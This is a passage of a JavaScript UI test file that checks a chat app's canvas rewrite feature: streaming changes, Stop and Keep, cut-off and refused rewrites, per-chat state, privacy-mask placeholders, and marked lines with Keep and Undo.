'use strict';
// The canvas rewrites in view: a change comes in as it is written, over the text, which stays as it was until the change
// is whole; Stop ends it, and what came becomes a version only with Keep what came; a change cut off at the length limit,
// refused by the service or broken off never takes the place of the canvas, and says so. A change and what it held belong
// to the chat it was asked in, also while another chat is open or the chat comes anew from the server. Under the privacy
// mask the screen shows the real names and the wire the placeholders. A rewrite that lands marks the lines it changed,
// above the text, with Keep and Undo; Undo loses no version that typing or another device made. Code of HTML, SVG or
// Mermaid shows the picture it draws under it, which follows the typing and loads only what a preview in a reply may.
// With a Sleutel of its own (see lib.js):
//   SLEUTEL_RUNNER_URL=http://127.0.0.1:18790 SLEUTEL_RUNNER_TOKEN=test node --test test/ui/canvas-live.test.js
const { test, before, after } = require('node:test');
const assert = require('node:assert/strict');
const fs = require('fs'), path = require('path');
const { stack, open, done, fromCdn, CDN } = require('./lib');
const { A, C } = require('../mock/events');

let app, ui, page, pv = null;
before(async () => { app = await stack(); ui = await open(app, { viewport: { width: 1280, height: 860 } }); page = ui.page; });
after(async () => { if (pv) await pv.close(); if (ui) await ui.close(); if (app) await app.stop(); await done(); });

const S = (fn, arg) => ui.sl(fn, arg);
const sleep = ms => new Promise(r => setTimeout(r, ms));
const until = async (fn, what, ms = 20000) => { for (const end = Date.now() + ms; ;) { if (await fn()) return; if (Date.now() > end) throw new Error('waited in vain for ' + what); await sleep(25); } };
const closeAll = async () => { for (let i = 0; i < 4 && await page.evaluate(() => !!document.querySelector('.menu, dialog[open]')); i++) await page.keyboard.press('Escape'); };
// A new chat with one question and its answer; gives the id of the chat.
async function chat(text) {
  await closeAll(); await S(() => window.__sl.newChat());
  await ui.say(text); await ui.reply();
  return S(() => window.__sl.current().id);
}
// The canvas of a chat as data: which version is shown, the texts and notes of its versions.
const canvasOf = id => S(id => {
  const c = window.__sl.app.chats.find(x => x.id === id), cv = c && c.canvas;
  return cv && { vi: cv.vi, texts: cv.versions.map(v => v.text), notes: cv.versions.map(v => v.note) };
}, id);
// A canvas "Notes on trees" with three versions in this chat, open.
const TREES = ['Trees grow slowly.', 'Trees grow slowly and live long.', 'Trees grow slowly, live long and give shade.'];
const NOTES = ['Start', 'Say how long they live', 'Add the shade'];
const trees = id => S(([id, texts, notes]) => {
  const sl = window.__sl, c = sl.app.chats.find(x => x.id === id), versions = texts.map((text, i) => ({ text, at: Date.now(), note: notes[i] }));
  c.canvas = { title: 'Notes on trees', kind: 'doc', lang: '', file: '', open: true, vi: 2, versions };
  sl.saveChats(); sl.renderAll();
}, [id, TREES, NOTES]);
const openChat = id => S(id => window.__sl.openChat(id), id);
// The text of the canvas in its box (a document opens to be read).
const editMode = async () => { if (!(await page.locator('#cvText').count())) await page.click('#canvas [aria-label="Edit"]'); };
// A long answer, 40 lines, that the pretend model writes a piece at a time.
const LONG = Array.from({ length: 40 }, (_, k) => `Line ${k + 1}: trees grow slowly and give shade in the summer.`).join('\n');
// The requests to a model; a change of the canvas is the one whose instructions start with 'You edit a '.
const MODEL = url => /\/(messages|chat\/completions|responses)$/.test(url.pathname);
const sysOf = b => typeof b.system === 'string' ? b.system : Array.isArray(b.system) ? b.system.map(x => (x && x.text) || '').join('\n')
  : ((b.messages || []).find(m => m.role === 'system') || {}).content || b.instructions || '';
const isChange = b => !!b && /^You edit a /.test(sysOf(b));
const asks = r => isChange(r.body);
const bodyOf = route => { try { return route.request().postDataJSON(); } catch { return null; } };
// A reply written out in the page itself, as the service would send it.
const stream = events => ({ status: 200, headers: { 'access-control-allow-origin': '*', 'content-type': 'text/event-stream' },
  body: events.flat(Infinity).map(e => typeof e === 'string' ? e : `data: ${JSON.stringify(e)}\n\n`).join('') });
// The change of the canvas answered in the page with these events (once), the other requests as ever.
async function answered(events, fn) {
  const handler = route => isChange(bodyOf(route)) ? route.fulfill(stream(events)) : route.fallback();
  await page.route(MODEL, handler);
  try { await fn(); } finally { await page.unroute(MODEL, handler); }
}
// The change request, sent with Enter.
const change = async what => { await page.fill('#canvas [aria-label="Change request"]', what); await page.press('#canvas [aria-label="Change request"]', 'Enter'); };
const liveText = () => page.evaluate(() => { const p = document.querySelector('#canvas .cv-busy.cv-live pre'); return p ? p.textContent : null; });
const lives = () => page.locator('#canvas .cv-live').count();
const helds = () => page.locator('#canvas .cv-held').count();
// What a held result says, and what came, as the pane shows them.
// The line gets its words a frame after the pane is in the page (a live region is read when its text changes).
const heldLine = async () => {
  const line = () => page.evaluate(() => { const l = document.querySelector('#canvas .cv-held [role="status"]'); return l ? l.textContent : null; });
  await until(async () => !!(await line()), 'the line of what was held', 5000).catch(() => {});
  return line();
};
const heldText = () => page.evaluate(() => { const p = document.querySelector('#canvas .cv-held pre'); return p ? p.textContent : null; });
const heldButton = name => page.locator('#canvas .cv-held button', { hasText: name });
// The button at the end of the change request: its name.
const goName = () => page.evaluate(() => { const b = document.querySelector('#canvas .cv-foot button'); return b && [b.getAttribute('aria-label'), b.title]; });
const focused = () => page.evaluate(() => { const f = document.activeElement; return f ? f.getAttribute('aria-label') || f.textContent : null; });
const toastText = () => page.evaluate(() => { const t = document.getElementById('toast'); return t.classList.contains('is-on') ? (t.querySelector('.toast-text') || t).textContent : ''; });
const noToast = () => S(() => { const t = document.getElementById('toast'); t.textContent = ''; t.classList.remove('is-on'); });
const ended = () => until(async () => !(await lives()), 'the change to end');
// The lines of a text (a last line end starts no line), and what the canvas says of the lines a change added and removed.
const linesOf = t => t === '' ? [] : t.replace(/\r?\n$/, '').split(/\r?\n/);
const summary = (added, removed) => { const a = added.length ?? added; return a || removed ? `${a} line${a === 1 ? '' : 's'} added, ${removed} removed` : 'No line changed'; };
const STOPPED = 'Stopped. The canvas is as it was.';
const CUT = 'The rewrite reached the length limit and was cut off. The canvas is as it was.';
const REFUSED = 'The service ended the rewrite before it was done. The canvas is as it was.';
const BROKE = 'The rewrite broke off: the connection dropped or the service went silent. The canvas is as it was.';

test('a rewrite comes in as it is written, and the canvas keeps its text until it is whole', async () => {
  const id = await chat('say: The chat whose canvas is rewritten.');
  await trees(id); await editMode(); await noToast();
  app.model.script(r => asks(r) ? { text: LONG, pace: 60 } : null);
  try {
    await change('Make it longer');
    await until(async () => ((await liveText()) || '').startsWith('Line 1:'), 'the start of the answer in the canvas');
    // While it still streams: the start of the answer shows over the text, which is as it was.
    const now = await liveText();
    assert.ok(LONG.startsWith(now) && now.length < LONG.length, 'the pane shows the start of the answer');
    // The text is busy while it comes; the line that says so is not, so that a screen reader reads it.
    assert.equal(await page.locator('#canvas .cv-busy.cv-live:not([aria-busy]) pre[aria-busy="true"]').count(), 1);
    assert.equal(await page.textContent('#canvas .cv-live [role="status"]'), 'Sleutel is rewriting…');
    assert.deepEqual((await canvasOf(id)).texts, TREES, 'nothing is saved while it streams');
    assert.equal(await page.inputValue('#cvText'), TREES[2]);
    assert.deepEqual(await goName(), ['Stop the change', 'Stop the change']);
    await ended();
    assert.deepEqual(await canvasOf(id), { vi: 3, texts: [...TREES, LONG], notes: [...NOTES, 'Make it longer'] });
    assert.equal(await page.inputValue('#cvText'), LONG);
    // The 40 lines of the answer took the place of the one line of the canvas (step 3 names the lines that changed).
    assert.equal(await toastText(), 'Canvas updated: 40 lines added, 1 removed. Keep or Undo it above the text.');
    assert.deepEqual(await goName(), ['Apply change', 'Apply change']);
    assert.equal(await helds(), 0);
  } finally { app.model.script(null); }
});

test('Stop ends a rewrite: Keep what came saves it, Discard leaves the canvas as it was', async () => {
  const id = await chat('say: The chat whose rewrite is stopped.');
  await trees(id); await editMode();
  app.model.script(r => asks(r) ? { text: LONG, pace: 60 } : null);
  const stopWithText = async () => {
    await change('Say it shorter');
    await until(async () => ((await liveText()) || '').length > 60, 'some of the answer');
    assert.deepEqual(await goName(), ['Stop the change', 'Stop the change']);
    await page.click('#canvas .cv-foot button[aria-label="Stop the change"]');
    await until(async () => await helds() === 1, 'what came, held');
  };
  try {
    await stopWithText();
    assert.equal(await heldLine(), STOPPED);
    assert.deepEqual((await canvasOf(id)).texts, TREES, 'the canvas is as it was');
    assert.equal(await page.inputValue('#cvText'), TREES[2]);
    assert.deepEqual(await goName(), ['Apply change', 'Apply change']);
    const came = await heldText();
    assert.ok(came.length > 60 && LONG.startsWith(came) && came.length < LONG.length, 'the pane holds what came');
    // The focus is on Keep what came, which the line describes.
    assert.deepEqual(await page.evaluate(() => { const f = document.activeElement; return [f.textContent, document.getElementById(f.getAttribute('aria-describedby')).textContent]; }),
      ['Keep what came', STOPPED]);
    await noToast();
    await heldButton('Keep what came').click();
    assert.deepEqual(await canvasOf(id), { vi: 3, texts: [...TREES, came], notes: [...NOTES, 'Say it shorter (stopped)'] });
    assert.equal(await helds(), 0);
    // What came took the place of the one line of the canvas (step 3 names the lines that changed).
    assert.equal(await toastText(), `Canvas updated: ${summary(linesOf(came), 1)}. Keep or Undo it above the text.`);
    assert.equal(await focused(), 'Change request');
    // Again, and Discard.
    await stopWithText();
    await heldButton('Discard').click();
    assert.equal((await canvasOf(id)).texts.length, 4);
    assert.equal(await helds(), 0);
    assert.equal(await focused(), 'Change request');
  } finally { app.model.script(null); }
  // Stopped before any of it came: nothing is held, and the toast says so.
  let go = () => {}; const gate = new Promise(r => { go = r; });
  const held = async route => { if (isChange(bodyOf(route))) await gate; await route.fallback().catch(() => {}); };
  await page.route(MODEL, held);
  try {
    await noToast();
    await change('Say it in three words');
    await page.waitForSelector('#canvas .cv-live');
    await page.click('#canvas .cv-foot button[aria-label="Stop the change"]');
    await ended();
    assert.equal(await toastText(), 'The change was stopped. The canvas is as it was. Your request is back in the box below the canvas.');
    assert.equal(await helds(), 0);
    assert.equal((await canvasOf(id)).texts.length, 4);
    assert.equal(await focused(), 'Change request');
  } finally { go(); await page.unroute(MODEL, held); }
});

test('a rewrite cut off at the length limit leaves the canvas as it was and says so', async () => {
  const id = await chat('say: The chat whose rewrite is cut off.');
  await trees(id); await editMode();
  // Claude: stop_reason max_tokens.
  await answered(A.said('Trees are', 'max_tokens'), async () => {
    await change('Make it shorter');
    await until(async () => await helds() === 1, 'the cut-off rewrite, held');
  });
  assert.equal(await heldLine(), CUT);
  assert.equal(await heldText(), 'Trees are');
  assert.deepEqual((await canvasOf(id)).texts, TREES);
  assert.equal(await page.inputValue('#cvText'), TREES[2]);
  assert.equal(await focused(), 'Change request', 'no focus moves');
  await heldButton('Keep what came').click();
  assert.deepEqual(await canvasOf(id), { vi: 3, texts: [...TREES, 'Trees are'], notes: [...NOTES, 'Make it shorter (cut off)'] });
  // OpenAI: finish_reason length.
  const was = await S(() => [window.__sl.S.provider, window.__sl.S.model]);
  await ui.use('openai', 'gpt-6-sol');
  try {
    await answered([C.d({ role: 'assistant', content: '' }), C.d({ content: 'Trees are ' }), C.d({ content: 'tall' }), C.d({}, 'length'), C.usage(10, 5), C.DONE], async () => {
      await change('Say it again');
      await until(async () => await helds() === 1, 'the cut-off rewrite of OpenAI, held');
    });
    assert.equal(await heldLine(), CUT);
    assert.equal(await heldText(), 'Trees are tall');
    assert.equal((await canvasOf(id)).texts.length, 4);
    await heldButton('Discard').click();
    // With a selected part: what came takes the place of the selection only.
    await trees(id); await editMode();
    await page.evaluate(() => { const t = document.getElementById('cvText'), i = t.value.indexOf('live long'); t.focus(); t.setSelectionRange(i, i + 'live long'.length); });
    await answered([C.d({ content: 'live for ages and' }), C.d({}, 'length'), C.DONE], async () => {
      await change('Say how long');
      await until(async () => await helds() === 1, 'the cut-off part, held');
    });
    assert.equal(await heldLine(), CUT);
    await heldButton('Keep what came').click();
    assert.deepEqual(await canvasOf(id), { vi: 3, texts: [...TREES, 'Trees grow slowly, live for ages and and give shade.'], notes: [...NOTES, 'Say how long (cut off)'] });
  } finally { await ui.use(...was); }
});

test('a rewrite that broke off or was refused says so and keeps the canvas', async () => {
  const id = await chat('say: The chat whose rewrites break.');
  await trees(id); await editMode();
  const held = async (events, what) => {
    await answered(events, async () => { await change(what); await ended(); });
    assert.deepEqual((await canvasOf(id)).texts, TREES, `${what}: the canvas is as it was`);
  };
  // A stream that ends before the answer did.
  await held([A.start(), A.open(0, { type: 'text', text: '' }), A.delta(0, A.text('Trees are'))], 'Make it shorter');
  assert.equal(await heldLine(), BROKE);
  assert.equal(await heldText(), 'Trees are');
  await heldButton('Keep what came').click();
  assert.deepEqual((await canvasOf(id)).notes.at(-1), 'Make it shorter (cut off)');
  await trees(id); await editMode();
  // An error of the service in the stream, after some text: in the words of explain().
  await held([A.start(), A.open(0, { type: 'text', text: '' }), A.delta(0, A.text('Trees are')), { type: 'error', error: { type: 'overloaded_error', message: 'Overloaded' } }], 'Say it again');
  const said = await page.evaluate(async () => (await import('/app/chat/api.js')).explain(Object.assign(new Error('Overloaded'), { status: 529 }), window.__sl.S.provider));
  assert.equal(await heldLine(), `The rewrite broke off. ${said} The canvas is as it was.`);
  await heldButton('Discard').click();
  // Refused by the service.
  await held(A.said('Trees are', 'refusal'), 'Say it differently');
  assert.equal(await heldLine(), REFUSED);
  await heldButton('Discard').click();
  // Cut off before any text: nothing to keep, the toast says so.
  await noToast();
  await held(A.said('', 'max_tokens'), 'Say it in none');
  assert.equal(await helds(), 0);
  assert.equal(await toastText(), CUT + ' Your request is back in the box below the canvas.');
});

test('a rewrite streams on in its own chat while another is open, and what was held waits there', async () => {
  const b = await chat('say: The chat opened meanwhile.'), a = await chat('say: The chat that asks.');
  await trees(b); await openChat(a); await trees(a); await editMode();
  app.model.script(r => asks(r) ? { text: LONG, pace: 60 } : null);
  try {
    await change('Make it longer');
    await until(async () => ((await liveText()) || '').length > 0, 'the start of the answer');
    await openChat(b);
    assert.equal(await lives(), 0, 'the canvas of the other chat shows no rewrite');
    assert.deepEqual(await goName(), ['Apply change', 'Apply change']);
    await sleep(300);
    await openChat(a);
    const now = await liveText();
    assert.ok(now && now.length > 0 && LONG.startsWith(now), 'back in the chat that asks, the text so far');
    await ended();
    assert.deepEqual((await canvasOf(a)).texts, [...TREES, LONG]);
    // Stopped in A; B opened and A again: what came still waits in A.
    await change('Say it shorter');
    await until(async () => ((await liveText()) || '').length > 60, 'some of the answer');
    await page.click('#canvas .cv-foot button[aria-label="Stop the change"]');
    await until(async () => await helds() === 1, 'what came, held');
    const came = await heldText();
    await openChat(b);
    assert.equal(await helds(), 0);
    await openChat(a);
    assert.equal(await helds(), 1);
    assert.equal(await heldLine(), STOPPED);
    await heldButton('Keep what came').click();
    assert.deepEqual((await canvasOf(a)).texts, [...TREES, LONG, came]);
    assert.deepEqual(await canvasOf(b), { vi: 2, texts: TREES, notes: NOTES }, 'the other chat never changes');
  } finally { app.model.script(null); }
});

test('a canvas that came anew from the server while it was rewritten gets the rewrite', async () => {
  const id = await chat('say: The chat that comes anew.');
  await trees(id); await editMode();
  app.model.script(r => asks(r) ? { text: LONG, pace: 60 } : null);
  try {
    await change('Make it longer');
    await until(async () => ((await liveText()) || '').length > 0, 'the start of the answer');
    // The chat comes anew from the server, with a version another device added.
    await S(id => {
      const sl = window.__sl, i = sl.app.chats.findIndex(x => x.id === id), x = JSON.parse(JSON.stringify(sl.app.chats[i]));
      x.canvas.versions.push({ text: 'Trees from the other device.', at: Date.now(), note: 'Your edit' }); x.canvas.vi = 3;
      sl.app.chats[i] = x; sl.renderAll();
    }, id);
    assert.equal(await lives(), 1, 'the rewrite still shows');
    const before = (await liveText()).length;
    await until(async () => ((await liveText()) || '').length > before, 'more of the answer, in the canvas drawn anew');
    await ended();
    assert.deepEqual(await canvasOf(id), { vi: 4, texts: [...TREES, 'Trees from the other device.', LONG], notes: [...NOTES, 'Your edit', 'Make it longer'] });
  } finally { app.model.script(null); }
});

test('under the privacy mask a rewrite streams with the real names on screen and placeholders on the wire', async () => {
  const was = await S(() => { const S = window.__sl.S; return JSON.stringify({ mask: S.mask, localUrl: S.localUrl, provider: S.provider, model: S.model }); });
  await S(() => { const S = window.__sl.S; S.mask = { ...S.mask, on: true, detect: true }; window.__sl.saveSettings(); });
  await ui.use('local', 'local-test-model'); await ui.use('anthropic', 'claude-sonnet-5');
  // The local model finds the name; the service answers with its placeholder, cut in two by the pieces it streams in.
  const kind = r => /^List the personal names/.test(sysOf(r.body)) ? 'names' : asks(r) ? 'change' : 'other';
  let answer = '';
  app.model.script(r => {
    if (kind(r) === 'names') return { text: JSON.stringify(['Sofie Janssens'].filter(n => r.said.includes(n))) };
    if (kind(r) !== 'change') return null;
    const ph = (r.said.match(/⟦NAME-\d+⟧/) || ['⟦NAME-1⟧'])[0];
    answer = 'Thank you for the tulips, dear neighbour, from'.padEnd(46, ' ') + ' ' + ph + '.\n' + Array.from({ length: 12 }, (_, k) => `Line ${k + 1}, written for ${ph} by hand.`).join('\n');
    return { text: answer, pace: 60 };
  });
  try {
    const id = await chat('say: Hi.');
    await S(id => { const sl = window.__sl, c = sl.app.chats.find(x => x.id === id); c.canvas = { open: true, title: 'Letter', kind: 'doc', lang: '', file: '', vi: 0, versions: [{ text: 'Dear Sofie Janssens,\n\nThank you for the tulips.', at: Date.now(), note: 'Start' }] }; sl.saveChats(); sl.renderAll(); }, id);
    app.model.requests.length = 0;
    // Every text the pane shows is noted.
    await page.evaluate(() => {
      window.__shown = []; const box = document.getElementById('canvas');
      window.__seeing = new MutationObserver(() => { const p = box.querySelector('.cv-live pre'); if (p) window.__shown.push(p.textContent); });
      window.__seeing.observe(box, { subtree: true, childList: true, characterData: true });
    });
    await change('Make it warmer');
    await ended();
    const shown = await page.evaluate(() => { window.__seeing.disconnect(); return window.__shown; });
    assert.ok(shown.length > 3, `the pane was drawn as it came (${shown.length} times)`);
    assert.deepEqual(shown.filter(t => t.includes('⟦')), [], 'no placeholder, whole or in part, on the screen');
    assert.ok(shown.some(t => t.includes('from Sofie Janssens.')), 'the real name on the screen');
    const cv = await canvasOf(id);
    assert.equal(cv.texts.length, 2);
    assert.match(cv.texts[1], /^Thank you for the tulips, dear neighbour, from +Sofie Janssens\.\nLine 1, written for Sofie Janssens by hand\./);
    assert.doesNotMatch(cv.texts[1], /⟦/);
    const away = app.model.requests.filter(r => r.provider !== 'local'), change1 = away.filter(asks);
    assert.equal(change1.length, 1);
    assert.deepEqual(away.filter(r => /Sofie|Janssens/.test(JSON.stringify(r.body))).map(kind), [], 'no real name went to the service');
    assert.match(JSON.stringify(change1[0].body), /Dear ⟦NAME-\d+⟧,/);
    const hint = await page.evaluate(async () => (await import('/app/features/mask.js')).MASK_HINT);
    assert.ok(sysOf(change1[0].body).endsWith('\n\n' + hint), 'the instructions end with the hint of the mask');
  } finally {
    app.model.script(null);
    await S(was => { const S = window.__sl.S, w = JSON.parse(was); S.mask = w.mask; S.localUrl = w.localUrl; S.provider = w.provider; S.model = w.model; window.__sl.saveSettings(); }, was);
  }
});

test('a rewrite on its way counts as an answer asked for', async () => {
  const id = await chat('say: The chat that counts.');
  await trees(id); await editMode();
  const asking = () => S(() => window.__sl.app.asking);
  app.model.script(r => asks(r) ? { text: LONG, pace: 60 } : null);
  try {
    assert.equal(await asking(), 0);
    await change('Make it longer');
    await until(async () => ((await liveText()) || '').length > 0, 'the start of the answer');
    assert.equal(await asking(), 1, 'while it streams');
    await page.click('#canvas .cv-foot button[aria-label="Stop the change"]');
    await ended();
    assert.equal(await asking(), 0, 'after Stop');
    await heldButton('Discard').click();
    app.model.script(r => asks(r) ? { text: 'Trees are tall.' } : null);
    await change('Say it in three words'); await ended();
    assert.equal(await asking(), 0, 'after the end');
    assert.equal((await canvasOf(id)).texts.at(-1), 'Trees are tall.');
    app.model.script(r => asks(r) ? { error: { status: 500, message: 'Broken.' } } : null);
    await noToast();
    await change('Say it in two words'); await ended();
    assert.equal(await asking(), 0, 'after an error');
    // Since IMPROVE2 errors-6 without the Retry of a reply, and with the request back in its box.
    assert.equal(await toastText(), await page.evaluate(async () => { const m = await import('/app/chat/api.js'); return m.withoutRetry(m.explain(Object.assign(new Error('Broken.'), { status: 500 }), window.__sl.S.provider)); })
      + ' Your request is back in the box below the canvas.');
    assert.equal(await helds(), 0);
  } finally { app.model.script(null); }
});

// ---- Step 3: the lines a rewrite changed, marked, with Keep and Undo ----
// Before the tests that turn encryption on: a device opened after that would first have to be unlocked.
// A canvas of these lines in this chat, open; a document unless kind says code.
const setCanvas = (id, text, kind = 'doc', title = 'Notes') => S(([id, text, kind, title]) => {
  const sl = window.__sl, c = sl.app.chats.find(x => x.id === id);
  c.canvas = { title, kind, lang: kind === 'code' ? 'python' : '', file: '', open: true, vi: 0, versions: [{ text, at: Date.now(), note: 'Start' }] };
  sl.saveChats(); sl.renderAll();
}, [id, text, kind, title]);
const reviews = (p = page) => p.locator('#canvas .cv-review').count();
// The panel of the changes as data: its name, its line, and its lines: '+' an added one, '-' a removed one, '=' one
// around them, and the unchanged lines between two runs ('⋯ N unchanged lines'), each with all its text (the words a
// screen reader hears too).
const review = (p = page) => p.evaluate(() => {
  const r = document.querySelector('#canvas .cv-review'); if (!r) return null;
  const kind = n => n.tagName === 'INS' ? '+' : n.tagName === 'DEL' ? '-' : n.classList.contains('cv-gap') ? '' : '=';
  return { name: r.getAttribute('aria-label'), line: r.querySelector('.cv-review-line').textContent,
    rows: [...r.querySelectorAll('.cv-lines > *')].map(n => kind(n) + n.textContent) };
});
const reviewButton = (name, p = page) => p.locator('#canvas .cv-review button', { hasText: new RegExp(`^${name}$`) });
// The answer of the pretend model to a change of the canvas, once, as it is.
async function rewrite(what, answer) {
  app.model.script(r => asks(r) ? { text: answer } : null);
  try { await change(what); await ended(); } finally { app.model.script(null); }
}
const updated = sum => `Canvas updated: ${sum}. Keep or Undo it above the text.`;

test('a rewrite marks the lines it changed, and a screen reader hears which', async () => {
  const id = await chat('say: The chat whose rewrite is marked.');
  await setCanvas(id, 'one\ntwo\nthree'); await editMode(); await noToast();
  assert.equal(await reviews(), 0, 'no panel before a rewrite');
  await rewrite('Change the second line and add a fourth', 'one\nTWO\nthree\nfour');
  assert.deepEqual(await review(), { name: 'Changes Sleutel made', line: '2 lines added, 1 removed',
    rows: ['=one', '-Removed: two', '+Added: TWO', '=three', '+Added: four'] });
  assert.equal(await toastText(), updated('2 lines added, 1 removed'));
  // The words that say what a line is are for a screen reader only; on screen a bar and a sign say it.
  const looks = await page.evaluate(() => [...document.querySelectorAll('#canvas .cv-review ins, #canvas .cv-review del')].map(n => {
    const w = n.firstElementChild.getBoundingClientRect(), sign = getComputedStyle(n, '::before').content;
    return [n.firstElementChild.textContent, w.width <= 1 && w.height <= 1, sign !== 'none' && sign !== 'normal'];
  }));
  assert.deepEqual(looks, [['Removed: ', true, true], ['Added: ', true, true], ['Added: ', true, true]]);
  const ax = await page.locator('#canvas .cv-review').ariaSnapshot();
  assert.match(ax, /region "Changes Sleutel made"/);
  for (const words of ['Removed: two', 'Added: TWO', 'Added: four']) assert.ok(ax.includes(words), `a screen reader hears "${words}":\n${ax}`);
  assert.equal(await focused(), 'Change request', 'the focus stayed in the change request');
  // The text box under the panel holds the new text and takes typing.
  const box = await page.evaluate(() => {
    const r = document.querySelector('#canvas .cv-review').getBoundingClientRect(), t = document.getElementById('cvText').getBoundingClientRect();
    return { below: t.top >= r.bottom - 1, high: t.height };
  });
  assert.ok(box.below && box.high > 100, `the text box is under the panel and usable (${JSON.stringify(box)})`);
  assert.equal(await page.inputValue('#cvText'), 'one\nTWO\nthree\nfour');
  await page.click('#cvText'); await page.keyboard.press('Control+End'); await page.keyboard.type(' and five');
  assert.equal(await page.inputValue('#cvText'), 'one\nTWO\nthree\nfour and five');
});

test('Keep keeps the change and the marks go', async () => {
  const id = await chat('say: The chat whose change is kept.');
  const L = Array.from({ length: 10 }, (_, k) => `Line ${k + 1}`);
  await setCanvas(id, L.join('\n')); await editMode();
  const next = [L[0], 'Line two', ...L.slice(2, 8), '', ...L.slice(8)].join('\n');
  await rewrite('Spell out two and leave room before nine', next);
  // One line around each run of changes; between the runs, how many lines did not change. An empty line is said so.
  assert.deepEqual(await review(), { name: 'Changes Sleutel made', line: '2 lines added, 1 removed',
    rows: ['=Line 1', '-Removed: Line 2', '+Added: Line two', '=Line 3', '⋯ 4 unchanged lines', '=Line 8', '+Added: empty line', '=Line 9'] });
  const blank = await page.evaluate(() => { const n = [...document.querySelectorAll('#canvas .cv-review ins')].pop(); return n.getBoundingClientRect().height; });
  assert.ok(blank >= 10, `an empty line shows as a line (${blank} px)`);
  await reviewButton('Keep').click();
  assert.equal(await reviews(), 0, 'the marks go');
  assert.deepEqual(await canvasOf(id), { vi: 1, texts: [L.join('\n'), next], notes: ['Start', 'Spell out two and leave room before nine'] });
  assert.equal(await page.inputValue('#cvText'), next);
  assert.equal(await focused(), 'Change request');
  // Not when the version is shown again either.
  await page.click('#canvas [aria-label="Previous version"]'); await page.click('#canvas [aria-label="Next version"]');
  assert.equal(await reviews(), 0);
});

test('Undo puts the canvas back as it was before the change, with the versions it took the place of', async () => {
  const id = await chat('say: The chat whose change is undone.');
  await trees(id); await editMode();
  // Asked on an earlier version that is still shown when the change comes: the versions after it give way.
  await page.click('#canvas [aria-label="Previous version"]');
  assert.equal(await page.textContent('#canvas .ver span'), '2/3');
  await noToast();
  await rewrite('Say they grow fast', 'Trees grow fast.');
  assert.deepEqual(await canvasOf(id), { vi: 2, texts: [TREES[0], TREES[1], 'Trees grow fast.'], notes: [NOTES[0], NOTES[1], 'Say they grow fast'] });
  assert.equal(await toastText(), updated('1 line added, 1 removed'));
  assert.deepEqual((await review()).rows, ['-Removed: ' + TREES[1], '+Added: Trees grow fast.']);
  const at = await S(id => window.__sl.app.chats.find(c => c.id === id).updatedAt, id);
  await sleep(5); await noToast();
  await reviewButton('Undo').click();
  assert.deepEqual(await canvasOf(id), { vi: 1, texts: TREES, notes: NOTES }, 'the versions and the version shown of before');
  assert.equal(await toastText(), 'Undone: the canvas is as it was before the change.');
  assert.equal(await reviews(), 0);
  assert.equal(await page.textContent('#canvas .ver span'), '2/3');
  assert.equal(await page.inputValue('#cvText'), TREES[1]);
  assert.equal(await focused(), 'Change request');
  assert.ok(await S(id => window.__sl.app.chats.find(c => c.id === id).updatedAt, id) > at, 'the chat is newer, so that it goes to the other devices');
});

test('typing after a rewrite keeps it and its marks go; Undo after an edit from another device adds the text from before as a new version and loses nothing', async () => {
  const id = await chat('say: The chat typed in after a rewrite.');
  await trees(id); await editMode();
  await rewrite('Say they grow fast', 'Trees grow fast.');
  assert.equal(await reviews(), 1);
  // Typing is saved when it pauses: the change is kept, and the panel goes from the page at once (typing draws no canvas).
  await page.evaluate(() => { document.getElementById('cvText').__mine = true; });
  await page.click('#cvText'); await page.keyboard.press('Control+End'); await page.keyboard.type(' Typed here.');
  await sleep(900);
  assert.equal(await reviews(), 0, 'the panel is gone');
  assert.equal(await page.evaluate(() => document.getElementById('cvText').__mine), true, 'the same text box, not drawn again');
  assert.deepEqual(await canvasOf(id), { vi: 4, texts: [...TREES, 'Trees grow fast.', 'Trees grow fast. Typed here.'], notes: [...NOTES, 'Say they grow fast', 'Your edit'] });
  await page.click('#canvas [aria-label="Previous version"]');
  assert.equal(await page.inputValue('#cvText'), 'Trees grow fast.');
  assert.equal(await reviews(), 0, 'and so is the mark');
  await page.click('#canvas [aria-label="Next version"]');
  // Another rewrite; then another device adds a version after it, which the chat shows when it comes.
  await rewrite('Say very fast', 'Trees grow very fast.');
  assert.equal(await reviews(), 1);
  await S(id => {
    const sl = window.__sl, i = sl.app.chats.findIndex(x => x.id === id), x = JSON.parse(JSON.stringify(sl.app.chats[i]));
    x.canvas.versions.push({ text: 'Trees from the other device.', at: Date.now(), note: 'Your edit' }); x.canvas.vi = x.canvas.versions.length - 1;
    sl.app.chats[i] = x; sl.renderAll();
  }, id);
  assert.equal(await reviews(), 0, 'another version is shown');
  await page.click('#canvas [aria-label="Previous version"]');
  assert.equal(await reviews(), 1, 'the rewrite shown again, with its marks');
  await noToast();
  await reviewButton('Undo').click();
  const was = [...TREES, 'Trees grow fast.', 'Trees grow fast. Typed here.', 'Trees grow very fast.', 'Trees from the other device.'];
  assert.deepEqual(await canvasOf(id), { vi: 7, texts: [...was, 'Trees grow fast. Typed here.'], notes: [...NOTES, 'Say they grow fast', 'Your edit', 'Say very fast', 'Your edit', 'Undo: Say very fast'] });
  assert.equal(await toastText(), 'The canvas changed since: the text from before the change is now its last version.');
  assert.equal(await reviews(), 0);
  assert.equal(await page.inputValue('#cvText'), 'Trees grow fast. Typed here.');
});

test('the marks stay with their version and their chat', async () => {
  const b = await chat('say: The other chat.'), id = await chat('say: The chat whose marks stay.');
  await trees(b); await openChat(id);
  const L = Array.from({ length: 7 }, (_, k) => `Line ${k + 1}`);
  await setCanvas(id, L.join('\n')); await editMode();
  await rewrite('Use Roman numbers for two and six', [L[0], 'Line II', ...L.slice(2, 5), 'Line VI', L[6]].join('\n'));
  const marked = { name: 'Changes Sleutel made', line: '2 lines added, 2 removed',
    rows: ['=Line 1', '-Removed: Line 2', '+Added: Line II', '=Line 3', '⋯ 1 unchanged line', '=Line 5', '-Removed: Line 6', '+Added: Line VI', '=Line 7'] };
  assert.deepEqual(await review(), marked);
  // The arrows to another version hide the panel; back again, it shows.
  await page.click('#canvas [aria-label="Previous version"]');
  assert.equal(await reviews(), 0);
  await page.click('#canvas [aria-label="Next version"]');
  assert.deepEqual(await review(), marked);
  // Another chat shows its own canvas, without the panel.
  await openChat(b);
  assert.equal(await page.textContent('#canvas .cv-title'), 'Notes on trees');
  assert.equal(await reviews(), 0);
  await openChat(id);
  assert.deepEqual(await review(), marked);
  // A copy of the chat from the server with the same canvas keeps the panel; one with another canvas drops it.
  await S(id => {
    const sl = window.__sl, i = sl.app.chats.findIndex(x => x.id === id);
    sl.app.chats[i] = JSON.parse(JSON.stringify(sl.app.chats[i])); sl.renderAll();
  }, id);
